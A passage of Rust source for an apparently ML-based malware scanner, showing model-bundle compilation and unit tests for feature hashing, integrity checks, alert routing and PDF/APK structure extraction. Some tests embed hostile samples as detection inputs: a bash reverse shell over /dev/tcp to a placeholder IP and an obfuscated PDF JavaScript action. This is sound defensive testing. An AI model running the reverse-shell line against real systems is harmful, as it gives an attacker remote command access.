            }));
        }
        models.push(merged);
    }

    let bundle = MlBundle::new(meta, models);
    bundle.write_file(out_path)
}

/// Compile one or more LightGBM `.model` text files into a compact, BLAKE3-verified `.scml` bundle.
/// Supports `+`-separated component paths per specialist (e.g. `elf=a.model+b.model`) to merge
/// diverse bagged GBDT + ExtraTrees ensembles into one zero-overhead specialist.
pub fn compile_bundle(specs: &[CompileSpec], metadata: &str, out_path: &Path) -> Result<usize> {
    if specs.is_empty() {
        bail!("ml-compile requires at least one --model KIND=FILE.model");
    }
    let mut models = Vec::with_capacity(specs.len());
    for sp in specs {
        let raw_str = sp.path.to_string_lossy();
        let parts: Vec<&str> = if !sp.path.exists() && raw_str.contains('+') {
            raw_str.split('+').filter(|s| !s.is_empty()).collect()
        } else {
            vec![raw_str.as_ref()]
        };
        let mut comps = Vec::with_capacity(parts.len());
        for p_str in parts {
            let p = Path::new(p_str);
            let text = std::fs::read_to_string(p)
                .with_context(|| format!("reading LightGBM model {}", p.display()))?;
            let m = GbdtModel::from_lgbm_text(&text, sp.kind, sp.threshold_report, sp.threshold_alert)
                .with_context(|| format!("parsing LightGBM model {}", p.display()))?;
            comps.push(m);
        }
        models.push(GbdtModel::merge_average(comps)?);
    }
    let bundle = MlBundle::new(metadata, models);
    bundle.write_file(out_path)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn murmurhash3_matches_sklearn_vectors() {
        // Verified directly against sklearn.utils.murmurhash3_32(s, seed=0, positive=False)
        assert_eq!(features::murmurhash3_x86_32(b".text", 0), -2097954141);
        assert_eq!(features::murmurhash3_x86_32(b".rdata", 0), 2109480414);
        assert_eq!(features::murmurhash3_x86_32(b"kernel32.dll", 0), 814237301);
        assert_eq!(features::murmurhash3_x86_32(b"kernel32.dll:CreateFileA", 0), 1443906363);
        assert_eq!(features::murmurhash3_x86_32(b".text:MEM_EXECUTE", 0), -1798241538);
        assert_eq!(features::murmurhash3_x86_32(b"123456", 0), -1084167496);

        let mut v = [0.0f32; 50];
        features::feature_hasher_add(&mut v, b".text", 1.0, true);
        features::feature_hasher_add(&mut v, b".rdata", 1.0, true);
        assert_eq!(v[14], 1.0);
        assert_eq!(v[41], -1.0);
    }

    #[test]
    fn scml_roundtrip_and_saabas_attribution() {
        let lgb = "\
tree
version=v4
num_class=1
num_tree_per_iteration=1
label_index=0
max_feature_idx=695
objective=binary sigmoid:1

Tree=0
num_leaves=3
num_cat=0
split_feature=1 519
threshold=6.5 10.5
decision_type=2 2
left_child=-1 -2
right_child=1 -3
leaf_value=-1.0 0.5 2.0
leaf_count=100 50 50
shrinkage=1
end of trees
";
        let m = GbdtModel::from_lgbm_text(lgb, ModelKind::Elf, 0.7, 0.95).unwrap();
        let bundle = MlBundle::new("unit-test", vec![m]);
        let bytes = bundle.serialize().unwrap();
        let loaded = MlBundle::from_bytes(&bytes).unwrap();
        assert_eq!(loaded.metadata, "unit-test");
        let lm = loaded.get(ModelKind::Elf).unwrap();

        let mut x = vec![0.0f32; 696];
        x[1] = 7.2; // > 6.5 -> node 1
        x[519] = 20.0; // > 10.5 -> leaf 2 = 2.0
        let ev = lm.evaluate_explained(&x);
        assert!((ev.logit - 2.0).abs() < 1e-6);
        let contrib_sum: f32 = ev.group_contribs.iter().sum::<f32>() + lm.base_logit;
        assert!((contrib_sum as f64 - ev.logit).abs() < 1e-4, "Saabas sum {contrib_sum} != logit {}", ev.logit);

        // Corrupt a byte -> BLAKE3 integrity error
        let mut bad = bytes.clone();
        let last = bad.len() - 1;
        bad[last] ^= 0xff;
        assert!(MlBundle::from_bytes(&bad).is_err());
    }

    #[test]
    fn evaluate_routing_and_alert_policy() {
        let lgb = "\
tree
version=v4
num_class=1
num_tree_per_iteration=1
label_index=0
max_feature_idx=695
objective=binary sigmoid:1

Tree=0
num_leaves=2
num_cat=0
split_feature=0
threshold=500.0
decision_type=2
left_child=-1
right_child=-2
leaf_value=-4.0 4.0
leaf_count=50 50
shrinkage=1
end of trees
";
        let m = GbdtModel::from_lgbm_text(lgb, ModelKind::Elf, 0.70, 0.95).unwrap();
        let bundle = MlBundle::new("routing-test", vec![m]);

        // Synthetic ELF > 500 bytes -> leaf 1 (+4.0 -> sigmoid = 0.982 >= 0.95)
        let mut big_elf = vec![0x90u8; 1024];
        big_elf[..4].copy_from_slice(b"\x7fELF");
        let rep = evaluate_file(&bundle, &big_elf, None).expect("ELF routed");
        assert_eq!(rep.model, ModelKind::Elf);
        assert!(rep.malicious);
        assert!(rep.suspicious);
        assert_eq!(rep.indicator, "ML.ZeroDay.ELF");
        assert!(rep.json().contains("\"model\":\"elf\""));

        // Report policy leaves matches untouched; Alert policy adds ML.ZeroDay.ELF
        let mut hits = Vec::new();
        apply_alerts(&rep, Policy::Report, &mut hits, false);
        assert!(hits.is_empty());
        apply_alerts(&rep, Policy::Alert, &mut hits, false);
        assert_eq!(hits, vec!["ML.ZeroDay.ELF".to_string()]);

        // Small ELF (300 bytes <= 500) -> leaf 0 (-4.0 -> sigmoid = 0.018 < 0.70)
        let mut small_elf = vec![0x00u8; 300];
        small_elf[..4].copy_from_slice(b"\x7fELF");
        let rep2 = evaluate_file(&bundle, &small_elf, None).expect("small ELF routed");
        assert!(!rep2.suspicious);
        assert!(!rep2.malicious);

        // Plain text file is not routed to ELF specialist
        let txt = vec![b'A'; 1024];
        assert!(evaluate_file(&bundle, &txt, None).is_none());
    }

    #[test]
    fn embedded_script_specialist_detects_revshell_and_allows_benign() {
        let model = embedded_script_model().expect("embedded script_model.scml loads");
        assert_eq!(model.kind, ModelKind::Script);

        let malicious_sh = b"#!/bin/bash\nexec 5<>/dev/tcp/198.51.100.42/4444; cat <&5 | while read line; do $line 2>&5 >&5; done\n";
        let rep = evaluate_embedded_script(malicious_sh).expect("malicious shell scored");
        assert!(rep.malicious, "expected reverse shell malicious, got score={}", rep.score);
        assert_eq!(rep.indicator, "ML.ZeroDay.Script");

        let benign_py = b"#!/usr/bin/env python3\nimport json\ndef format_greeting(name: str) -> str:\n    return json.dumps({'hello': name})\nif __name__ == '__main__':\n    print(format_greeting('world'))\n";
        let rep_clean = evaluate_embedded_script(benign_py).expect("benign python scored");
        assert!(!rep_clean.malicious, "false positive on benign script: score={}", rep_clean.score);
    }

    #[test]
    fn v2_derived_features_and_ensemble_merge_preserve_saabas() {
        let mut elf = vec![0x90u8; 4096];
        elf[..4].copy_from_slice(b"\x7fELF");
        let f_v2 = features::extract_generic_v2(&elf);
        assert_eq!(f_v2.len(), features::GENERIC_V2_DIM);
        assert!(f_v2[696] > 8.0); // ln(4097)

        let m1 = GbdtModel::from_lgbm_text(
            "tree\nversion=v4\nnum_class=1\nnum_tree_per_iteration=1\nlabel_index=0\nmax_feature_idx=727\nobjective=binary sigmoid:1\n\nTree=0\nnum_leaves=2\nnum_cat=0\nsplit_feature=696\nthreshold=5.0\ndecision_type=2\nleft_child=-1\nright_child=-2\nleaf_value=-2.0 4.0\nleaf_count=50 50\nshrinkage=1\nend of trees\n",
            ModelKind::Elf,
            0.70,
            0.95,
        ).unwrap();
        let m2 = GbdtModel::from_lgbm_text(
            "tree\nversion=v4\nnum_class=1\nnum_tree_per_iteration=1\nlabel_index=0\nmax_feature_idx=727\nobjective=binary sigmoid:1\n\nTree=0\nnum_leaves=2\nnum_cat=0\nsplit_feature=696\nthreshold=5.0\ndecision_type=2\nleft_child=-1\nright_child=-2\nleaf_value=-1.0 2.0\nleaf_count=50 50\nshrinkage=1\nend of trees\n",
            ModelKind::Elf,
            0.70,
            0.95,
        ).unwrap();
        let merged = GbdtModel::merge_average(vec![m1, m2]).unwrap();
        let ev = merged.evaluate_explained(&f_v2);
        // Average of 4.0 and 2.0 == 3.0
        assert!((ev.logit - 3.0).abs() < 1e-5, "got logit {}", ev.logit);
        let saabas_sum: f32 = ev.group_contribs.iter().sum::<f32>() + merged.base_logit;
        assert!((saabas_sum as f64 - ev.logit).abs() < 1e-4);
        assert!(ev.group_contribs[FeatureGroup::DerivedStats as usize] > 0.0);
    }

    #[test]
    fn fast_node_f32_threshold_and_ilp_match_exact() {
        // Verify bit-for-bit IEEE-754 threshold equivalence across tricky f64 boundaries.
        let thresholds: &[f64] = &[
            0.0,
            -0.0,
            1e-46,
            -1e-46,
            1.0,
            1.0 + 1e-12,
            1.0 - 1e-12,
            -1.0 + 1e-12,
            -1.0 - 1e-12,
            0.123456789012345,
            -0.123456789012345,
            1e30,
            -1e30,
            f64::INFINITY,
            f64::NEG_INFINITY,
        ];
        for &t in thresholds {
            let tf = gbdt::f64_to_exact_f32_le(t);
            let mut probes = vec![0.0f32, -0.0, 1.0, -1.0, f32::MIN_POSITIVE, -f32::MIN_POSITIVE, f32::MAX, f32::MIN];
            if tf.is_finite() {
                probes.push(tf);
                probes.push(tf.next_up());
                probes.push(tf.next_down());
                probes.push(tf.next_up().next_up());
                probes.push(tf.next_down().next_down());
            }
            for x in probes {
                assert_eq!(
                    x <= tf,
                    (x as f64) <= t,
                    "mismatch for x={x:?} against t={t:?} (tf={tf:?})"
                );
            }
        }

        // Verify 16B FastNode 8-lane ILP predict_logit matches evaluate_explained bit-for-bit on embedded Script v2 (279t).
        let model = embedded_script_model().expect("embedded script_model.scml loads");
        for sample in [
            b"#!/bin/bash\nexec 5<>/dev/tcp/198.51.100.42/4444; cat <&5 | sh\n".as_slice(),
            b"#!/usr/bin/env python3\nprint('hello world')\n".as_slice(),
        ] {
            let feats = script_feat::extract_script_features_dim(sample, model.feature_dim as usize);
            let exact = model.evaluate_explained(&feats).logit;
            let fast = model.predict_logit(&feats);
            assert!((exact - fast).abs() < 1e-5, "exact={exact} vs fast={fast}");
            let (pruned_logit, was_pruned) = model.predict_logit_pruned(&feats, PRUNE_BELOW_LOGIT);
            if exact >= PRUNE_BELOW_LOGIT {
                assert!(!was_pruned, "must never prune sample above bound (exact={exact})");
                assert!((exact - pruned_logit).abs() < 1e-5);
            } else if was_pruned {
                assert!(pruned_logit < PRUNE_BELOW_LOGIT);
            }
        }
    }

    #[test]
    fn v3_god_mode_tri_family_roundtrip_and_struct_extractors() {
        // 1. ObliviousForest branchless exact check (depth 2 -> 4 leaves, bits: b0 | b1<<1)
        let ob = ObliviousForest::new(
            4,
            1.0,
            0.25,
            vec![2],
            vec![0, 1],
            vec![0.5, 1.5],
            vec![-2.0, -1.0, 1.0, 3.0],
        )
        .unwrap();
        // x[0]=1.0 > 0.5 (b0=1), x[1]=2.0 > 1.5 (b1=1) -> idx=3 -> leaf=3.0 + 0.25 = 3.25
        assert!((ob.predict_logit(&[1.0, 2.0, 0.0, 0.0]) - 3.25).abs() < 1e-6);
        // x[0]=0.0 <= 0.5 (b0=0), x[1]=2.0 > 1.5 (b1=1) -> idx=2 -> leaf=1.0 + 0.25 = 1.25
        assert!((ob.predict_logit(&[0.0, 2.0, 0.0, 0.0]) - 1.25).abs() < 1e-6);

        // 2. Int8 Quantized Residual TabularMlp roundtrip & forward pass
        let make_lin = |out_d: usize, in_d: usize, fill: i8, bias: f32| mlp::LinearI8 {
            out_dim: out_d,
            in_dim: in_d,
            weights_q: vec![fill; out_d * in_d],
            row_scales: vec![0.01; out_d],
            bias: vec![bias; out_d],
        };
        let make_ln = |d: usize| mlp::LayerNorm {
            gamma: vec![1.0; d],
            beta: vec![0.0; d],
        };
        let net = TabularMlp {
            in_dim: 4,
            mean: vec![0.0; 4],
            inv_std: vec![1.0; 4],
            fc_in: make_lin(8, 4, 10, 0.1),
            ln_in: make_ln(8),
            res_fc1: make_lin(8, 8, 5, 0.0),
            res_ln1: make_ln(8),
            res_fc2: make_lin(8, 8, 5, 0.0),
            res_ln2: make_ln(8),
            fc_mid: make_lin(4, 8, 10, 0.0),
            ln_mid: make_ln(4),
            fc_out: make_lin(1, 4, 20, 0.5),
        };
        let mlp_logit = net.predict_logit(&[1.0, 2.0, 3.0, 4.0]);
        assert!(mlp_logit.is_finite());

        // 3. Full `.scml` v2 GodSidecar roundtrip + Stage-1 gate + OOD disagreement
        let base_lgb = "tree\nversion=v4\nnum_class=1\nnum_tree_per_iteration=1\nlabel_index=0\nmax_feature_idx=3\nobjective=binary sigmoid:1\n\nTree=0\nnum_leaves=2\nnum_cat=0\nsplit_feature=0\nthreshold=0.5\ndecision_type=2\nleft_child=-1\nright_child=-2\nleaf_value=-5.0 5.0\nleaf_count=50 50\nshrinkage=1\nend of trees\n";
        let mut main_m = GbdtModel::from_lgbm_text(base_lgb, ModelKind::Elf, 0.70, 0.95).unwrap();
        let gate_m = GbdtModel::from_lgbm_text(base_lgb, ModelKind::Elf, 0.70, 0.95).unwrap();
        main_m.sidecar = Some(Box::new(GodSidecar {
            stage1_gate: Some(Box::new(gate_m)),
            stage1_gate_logit: -3.0,
            oblivious: Some(ob),
            weight_oblivious: 0.3,
            mlp: Some(net),
            weight_mlp: 0.2,
            weight_gbdt: 0.5,
            meta_bias: 0.0,
            view_spans: vec![],
        }));

        let bundle = MlBundle::new("scour-ml v3 test", vec![main_m]);
        let bytes = bundle.serialize().unwrap();
        assert_eq!(&bytes[..8], &gbdt::SCML_MAGIC_V2);
        let loaded = MlBundle::from_bytes(&bytes).unwrap();
        let lm = loaded.get(ModelKind::Elf).unwrap();

        // Clean sample cleared instantly by Stage-1 gate (-5.0 < -3.0)
        let ev_clean = lm.evaluate_god(&[0.0, 0.0, 0.0, 0.0], PRUNE_BELOW_LOGIT, false);
        assert!(ev_clean.stage1_cleared);
        assert!(ev_clean.score < 0.01);

        // Suspicious sample passes Stage-1 gate and runs full tri-family ensemble (GBDT + Oblivious + MLP)
        let ev_mal = lm.evaluate_god(&[1.0, 2.0, 3.0, 4.0], PRUNE_BELOW_LOGIT, false);
        assert!(!ev_mal.stage1_cleared);
        assert!(ev_mal.score > 0.90, "expected fused score > 0.90, got {}", ev_mal.score);
        assert!(ev_mal.disagreement > 0.0);

        // 4. PDF hex-obfuscated `/#4aavaScript` structural extractor test
        let pdf = b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Open#41ction << /S /#4aavaScript /JS (app.alert(1)) >> >>\nendobj\nstream\nhello\nendstream\nxref\ntrailer\nstartxref\n%%EOF\n";
        let pf = pdf_struct::extract_pdf_struct_features(pdf);
        assert!((pf[9] - 1.7).abs() < 0.05); // header_ver
        assert!(pf[20] >= 1.0);              // /JS
        assert!(pf[21] >= 1.0);              // /JavaScript (de-obfuscated!)
        assert!(pf[23] >= 1.0);              // /OpenAction (de-obfuscated!)

        // 5. APK structural manifest permission extractor test (synthetic ZIP with plain manifest)
        let mut zbuf = std::io::Cursor::new(Vec::new());
        {
            let mut zw = zip::ZipWriter::new(&mut zbuf);
            zw.start_file("AndroidManifest.xml", zip::write::SimpleFileOptions::default()).unwrap();
            use std::io::Write;
            zw.write_all(b"<manifest><uses-permission android:name=\"android.permission.READ_SMS\"/><action android:name=\"android.intent.action.BOOT_COMPLETED\"/></manifest>").unwrap();
            zw.finish().unwrap();
        }
        let af = apk_struct::extract_apk_struct_features(&zbuf.into_inner()).expect("apk struct parsed");
        assert!(af.iter().sum::<f32>() >= 2.0, "expected READ_SMS + BOOT_COMPLETED detected");
    }
}
